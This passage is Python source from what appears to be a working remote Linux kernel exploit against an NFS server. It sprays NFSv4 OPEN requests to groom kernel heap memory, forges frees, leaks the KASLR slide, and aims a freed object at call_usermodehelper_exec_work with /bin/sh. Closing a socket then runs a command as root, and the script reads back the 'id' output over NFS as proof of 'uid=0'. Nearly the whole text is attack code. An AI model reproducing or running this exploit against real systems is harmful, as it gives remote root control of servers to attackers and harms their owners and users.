            kk = {T: "T", S: "S", A: "A"}[x]
            if a["win"].read(x, W.CHUNK) == pre3[x]:
                fr[kk] = False
                log("   [!] %s=%#x untouched by the kfree (identical bytes)"
                    % (kk, x))
        log("   step4b[%d]: blob after the kfrees: %s" % (att, fr))
        if all(fr.values()):
            break
    rep["steps"].append(dict(step=4, frees=fr))

    # ---- reclaim
    nonce = [0]
    payload = {}
    got = {}

    def kind_at(addr):
        try:
            raw = a["win"].read(addr, W.CHUNK)
        except W.OutOfWindow:
            return None
        return payload.get(raw)

    def send(kind):
        nonce[0] += 1
        if kind == "A":
            nm = W.layout_A(a["conn_raw"], a["cumh"], nonce[0])
        elif kind == "S":
            nm = W.layout_S(T, a["sh"], nonce[0])
        else:
            nm = W.layout_T(T, a["cmd"], nonce[0], a["sh"])
        payload[nm] = kind
        return ch.open_name(nm, ch.opensess, ch.opensid)

    for kind in ("A", "S", "T"):
        tgt = {"A": A, "S": S, "T": T}[kind]
        sent = 0
        while sent < (96 if kind == "A" else 48):
            W.refresh(a, ch, s, log)
            if kind_at(tgt) == kind:
                break
            st = send(kind)
            sent += 1
            if st != 0:
                log("   OPEN st=%s at %d (spray stops)" % (W.sname(st), sent))
                break
        W.refresh(a, ch, s, log)
        log("   step4c: %s=%#x holds layout_%s after %d OPEN(s) (%s)"
            % (kind, tgt, kind, sent,
               "ok" if kind_at(tgt) == kind else "NO"))
    got = {k: kind_at(v) for k, v in (("A", A), ("S", S), ("T", T))}
    rep["steps"].append(dict(step=4, kinds=got))
    for kind in ("A", "S", "T"):
        tgt = {"A": A, "S": S, "T": T}[kind]
        for att in range(3):
            W.refresh(a, ch, s, log)
            cur = kind_at(tgt)
            if cur == kind:
                break
            log("   step4d: repair %s=%#x holds %s -> kfree + one OPEN"
                % (kind, tgt, cur))
            spare = vpairs(ch, log, "R%s%d" % (kind, att), (12, 16, 8), 1)
            forge_free_safe(ch, log, spare, [tgt], "rep" + kind)
            W.refresh(a, ch, s, log)
            send(kind)
            W.refresh(a, ch, s, log)
        got = {k: kind_at(v) for k, v in (("A", A), ("S", S), ("T", T))}
    if any(got[k] != k for k in "AST"):
        return dict(ok=False, why="layouts not in place: %s" % got, rep=rep,
                    A=A, S=S, T=T)

    # ---- preflight from the blob alone
    log("   step5: preflight from the leak")
    checks = W.preflight(a, A, S, T, log)
    rep["steps"].append(dict(step=5, preflight=checks))
    if not all(v for _, v in checks):
        return dict(ok=False, why="preflight failed", rep=rep, A=A, S=S, T=T)

    # ---- trigger
    log("   step6: close socket X only")
    try:
        os.makedirs(os.path.dirname(a["proof"]), exist_ok=True)
    except OSError:
        pass
    try:
        os.unlink(a["proof"])
    except OSError:
        pass
    n0 = len(W.dmesg())
    X.close()
    t0 = time.time()
    proof = None
    while time.time() - t0 < a["wait"]:
        time.sleep(0.2)
        try:
            proof = open(a["proof"], "rb").read().decode("latin1", "replace")
            break
        except OSError:
            pass
    d1 = W.dmesg()
    new = d1[n0:]
    bad = [l for l in new if any(k in l for k in
                                 ("BUG", "Oops", "list_del", "corruption",
                                  "general protection", "SLUB", "RIP:",
                                  "unable to handle"))]
    log("   proof file %s -> %r ; %d new dmesg lines, %d suspicious"
        % (a["proof"], proof, len(new), len(bad)))
    for l in new[-8:]:
        log("     " + l)
    rep["steps"].append(dict(step=6, proof=proof, new_dmesg=len(new),
                             suspicious=bad[-6:]))
    return dict(ok=bool(proof and "uid=0" in proof), proof=proof,
                suspicious=bad, rep=rep, A=A, S=S, T=T)


# ------------------------------------------------------------- proof read
def read_proof_nfs(ch, name=b"r", n=256):
    """LOOKUP+OPEN(CLAIM_FH)+READ of the proof over the NFS client itself."""
    ch.open_seq += 1
    q = ch.open_seq
    st, r, _ = ch.nf.call(F.compound(b"", [
        F.sequence(ch.opensid, q, 0, 0),
        F.p32(F.OP_PUTFH) + F.opaque(ch.dirfh),
        F.p32(F.OP_LOOKUP) + F.opaque(name),
        F.open_fh(ch.clid, b"prf-%d" % q)]), F.AUTH_UNIX)
    st2, ops = F.walk(r)
    if st2 != 0 or not ops or ops[-1][1] != 0:
        return None, "OPEN %s" % W.sname(ops[-1][1] if ops else st2)
    o = ops[-1][2]
    stateid = r[o:o + 16]
    ch.open_seq += 1
    st, r2, _ = ch.nf.call(F.compound(b"", [
        F.sequence(ch.opensid, ch.open_seq, 0, 0),
        F.p32(F.OP_PUTFH) + F.opaque(ch.dirfh),
        F.p32(F.OP_LOOKUP) + F.opaque(name),
        F.p32(OP_READ) + stateid + F.p64(0) + F.p32(n)]), F.AUTH_UNIX)
    st2, ops = F.walk(r2)
    if st2 != 0 or not ops or ops[-1][1] != 0:
        return None, "READ %s" % W.sname(ops[-1][1] if ops else st2)
    o = ops[-1][2]
    cnt = F.u32(r2, o + 4)
    return r2[o + 8:o + 8 + cnt], "ok"


def wait_proof(ch, a, log, secs):
    t0 = time.time()
    last = "not tried"
    while time.time() - t0 < secs:
        try:
            data, why = read_proof_nfs(ch)
        except (OSError, RuntimeError) as exc:
            data, why = None, repr(exc)
        last = why
        if data:
            return data, "nfs"
        time.sleep(0.25)
    return None, last


# ------------------------------------------------------------------ modes
def bootstrap(a, ch):
    ch.carrier = ch.create_session(4)
    st = ch.reclaim(ch.carrier)
    L("[P0] RECLAIM_COMPLETE -> %s" % W.sname(st))
    W.setup_export(ch)
    ch.opensess = ch.nf
    ch.opensid = ch.create_session(4)
    st = ch.open_name(b"p0-" + os.urandom(6).hex().encode(), ch.opensess,
                      ch.opensid)
    L("[P0] OPEN sanity -> %s" % W.sname(st))
    if st != 0:
        raise RuntimeError("OPEN does not work (%s)" % W.sname(st))
    return gate("P0 bootstrap (export + OPEN sanity)", True)


def mode_probe(a):
    rep = dict(mode="probe", t_start=time.time())
    ch = W.Ch(a.host, a.port)
    bootstrap(a, ch)
    L("[probe] export dir fh=%s" % ch.dirfh.hex())
    data, why = read_proof_nfs(ch)
    L("[probe] NFS READ of r -> %r (%s)" % (data, why))
    rep["proof_nfs"] = None if data is None else data.decode("latin1", "replace")
    rep["proof_nfs_why"] = why
    # one slide-hunt victim, to validate the vote on the wire
    rep["hunts"] = dict(slide=dict(rows=[], victims_done=0),
                        page=dict(rows=[], victims_done=0))
    a.slide_victims = 2
    s = ch.new_session(42, ngids=a.ngids, uid0=fresh_uid(a), prime=False)
    conns = bind_conns(ch, s.sid, a.nbind)
    L("[probe] one victim: binds %d primed %d"
      % (sum(1 for c in conns if c["status"] == 0), ch.prime(s)))
    w = arm_window(ch, s, L, tries=4, need_vote=False)
    if w["ok"]:
        slide, info = vote_slide(w["blob"])
        L("[probe] slide: %s %s" % (None if slide is None else
                                    "%#x" % (KTEXT + slide),
                                    slide_report(info)))
        rep["slide"] = None if slide is None else "%#x" % (KTEXT + slide)
        rep["slide_info"] = slide_report(info)
        rep["blob_len"] = len(w["blob"])
    W.disarm_all(ch, s)
    for c in conns:
        c["c"].close()
    rep["secs"] = round(time.time() - rep["t_start"], 2)
    rep["rpc"] = dict(N_RPC)
    return rep, 0


def mode_run(a):
    rep = dict(mode="run", host=a.host, port=a.port, gates=GATES,
               t_start=time.time(),
               hunts=dict(slide=dict(rows=[], victims_done=0),
                          page=dict(rows=[], victims_done=0)))
    ch = W.Ch(a.host, a.port)
    bootstrap(a, ch)
    t_boot = time.time() - rep["t_start"]

    try:
        slide, secs = slide_hunt(ch, a, rep)
    except BaseException as exc:
        L("[!] slide hunt aborted: %r" % (exc,))
        rep.update(ok=False, why="slide hunt aborted: %r" % (exc,),
                   secs=round(time.time() - rep["t_start"], 2), gates=GATES,
                   rpc=dict(N_RPC))
        return rep, 6
    if slide is None:
        rep.update(ok=False, why="no slide", secs=round(time.time()
                                                        - rep["t_start"], 2))
        return rep, 4
    text = KTEXT + slide
    cumh = text + OFF_CUMH
    sh = text + OFF_SH
    L("[P1] slide=%#x -> _text=%#x call_usermodehelper_exec_work=%#x"
      " /bin/sh=%#x" % (slide, text, cumh, sh))
    rep.update(slide="%#x" % slide, text="%#x" % text, cumh="%#x" % cumh,
               sh="%#x" % sh)
    h = rep["hunts"]["slide"]
    h["victims"] = h["victims_done"]
    h["secs"] = round(secs, 2)
    if a.stop == "slide":
        rep.update(ok=None, secs=round(time.time() - rep["t_start"], 2),
                   rpc=dict(N_RPC), stats=dict(ch.stats))
        return rep, 0

    try:
        w, s, secs = page_hunt(ch, a, rep)
    except BaseException as exc:
        L("[!] page hunt aborted: %r" % (exc,))
        rep.update(ok=False, why="page hunt aborted: %r" % (exc,),
                   secs=round(time.time() - rep["t_start"], 2), gates=GATES,
                   rpc=dict(N_RPC))
        return rep, 6
    if w is None:
        rep.update(ok=False, why="no watched page",
                   secs=round(time.time() - rep["t_start"], 2))
        return rep, 4
    rep["hunts"]["page"]["victims"] = rep["hunts"]["page"]["victims_done"]
    rep["hunts"]["page"]["secs"] = round(secs, 2)
    if a.stop == "page":
        rep.update(ok=None, secs=round(time.time() - rep["t_start"], 2),
                   rpc=dict(N_RPC), stats=dict(ch.stats))
        W.disarm_all(ch, s)
        return rep, 0
    rep["addresses"] = dict(win_base="%#x" % w["wb"],
                            next_page="%#x" % w["nxtaddr"],
                            t_off="%#x" % w["t_off"],
                            triple=[x for x in
                                    (r.get("triple") for r in
                                     rep["hunts"]["page"]["rows"]) if x][-1])

    w.update(cumh=cumh, sh=sh, cmd=a.cmd, proof=a.proof, maxsocks=a.maxsocks,
             wait=a.wait)
    L("[P3] chain on the watched page (armed slot t=%d at %#x, %d live"
      " re-reads so far)" % (w["t"], w["wb"], w.get("reads", 0)))
    try:
        res = chain_run(w, ch, s, w, L)
    except (OSError, RuntimeError) as exc:
        import traceback
        traceback.print_exc()
        res = dict(ok=False, why=repr(exc))
    except BaseException:
        # never leave an armed slot behind (gi=GROUP_INFO on a slot that a
        # later DESTROY/lease expiry would put_group_info on)
        W.disarm_all(ch, s)
        raise
    rep["chain"] = dict(ok=res.get("ok"), why=res.get("why"),
                        steps=res.get("rep", {}).get("steps"),
                        A=("%#x" % res["A"]) if res.get("A") else None,
                        S=("%#x" % res["S"]) if res.get("S") else None,
                        T=("%#x" % res["T"]) if res.get("T") else None)
    try:
        rep["dmesg_new_suspicious"] = res.get("suspicious")
    except Exception:
        pass

    # ---- proof: over NFS (primary), local bind-mount (cross-check)
    nfs, why = wait_proof(ch, a, L, a.wait)
    local = None
    try:
        local = open(a.proof, "rb").read().decode("latin1", "replace")
    except OSError as exc:
        local = None
    L("[P4] proof over NFS: %r (%s) ; local %s: %r"
      % (nfs, why, a.proof, local))
    rep["proof"] = None if nfs is None else nfs.decode("latin1", "replace")
    rep["proof_local"] = local
    rep["proof_why"] = why
    ok = bool(nfs and b"uid=0" in nfs) and bool(res.get("ok"))
    gate("P4 proof read back over NFS", bool(nfs and b"uid=0" in nfs),
         repr(nfs))
    try:
        W.disarm_all(ch, s, keep=())
    except (OSError, RuntimeError) as exc:
        L("[!] final disarm: %r" % (exc,))
    rep.update(ok=ok, secs=round(time.time() - rep["t_start"], 2),
               rpc=dict(N_RPC), stats=dict(ch.stats), boot_secs=round(t_boot, 2))
    rep["gates"] = GATES
    return rep, 0 if ok else 5


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("mode", nargs="?", default="run")
    ap.add_argument("--host", default="10.0.3.50")
    ap.add_argument("--port", type=int, default=2049)
    ap.add_argument("--slide-victims", type=int, default=12)
    ap.add_argument("--page-victims", type=int, default=8)
    ap.add_argument("--nbind", type=int, default=64)
    ap.add_argument("--npre", type=int, default=64)
    ap.add_argument("--presessions", type=int, default=48)
    ap.add_argument("--ngids", type=int, default=14)
    ap.add_argument("--prime-uid", type=int, default=4242)
    ap.add_argument("--wtries", type=int, default=6)
    ap.add_argument("--off-lo", type=lambda s: int(s, 0), default=0x180)
    ap.add_argument("--off-hi", type=lambda s: int(s, 0), default=0xEA0)
    ap.add_argument("--min-votes", type=int, default=2)
    ap.add_argument("--maxsocks", type=int, default=96)
    ap.add_argument("--budget", type=float, default=300.0)
    ap.add_argument("--wait", type=float, default=8.0)
    ap.add_argument("--cmd", default="id>/srv/nfs/shared/r")
    ap.add_argument("--proof", default="/srv/nfs/shared/r")
    ap.add_argument("--json", default=os.path.join(HERE, "remote_final.json"))
    ap.add_argument("--log", default=None)
    ap.add_argument("--recycle", action="store_true",
                    help="destroy spent slide-hunt victims (measured: makes"
                         " the neighbour page empty; never default)")
    ap.add_argument("--stop", default="", choices=("", "slide", "page"),
                    help="stop after a hunt (instrumentation)")
    a = ap.parse_args()
    a.cmd = a.cmd.encode()
    if a.log:
        _logf[0] = open(a.log, "w")
    try:
        import resource
        resource.setrlimit(resource.RLIMIT_NOFILE, (65535, 65535))
    except Exception:
        pass
    rep, rc = (mode_probe(a) if a.mode == "probe" else mode_run(a))
    rep.pop("t_start", None)
    with open(a.json, "w") as fh:
        json.dump(rep, fh, indent=1, default=str)
    L("[*] %s -> rc=%d ok=%s secs=%s rpc=%s"
      % (a.mode, rc, rep.get("ok"), rep.get("secs"), rep.get("rpc")))
    if _logf[0]:
        _logf[0].close()
    return rc


if __name__ == "__main__":
    sys.exit(main())
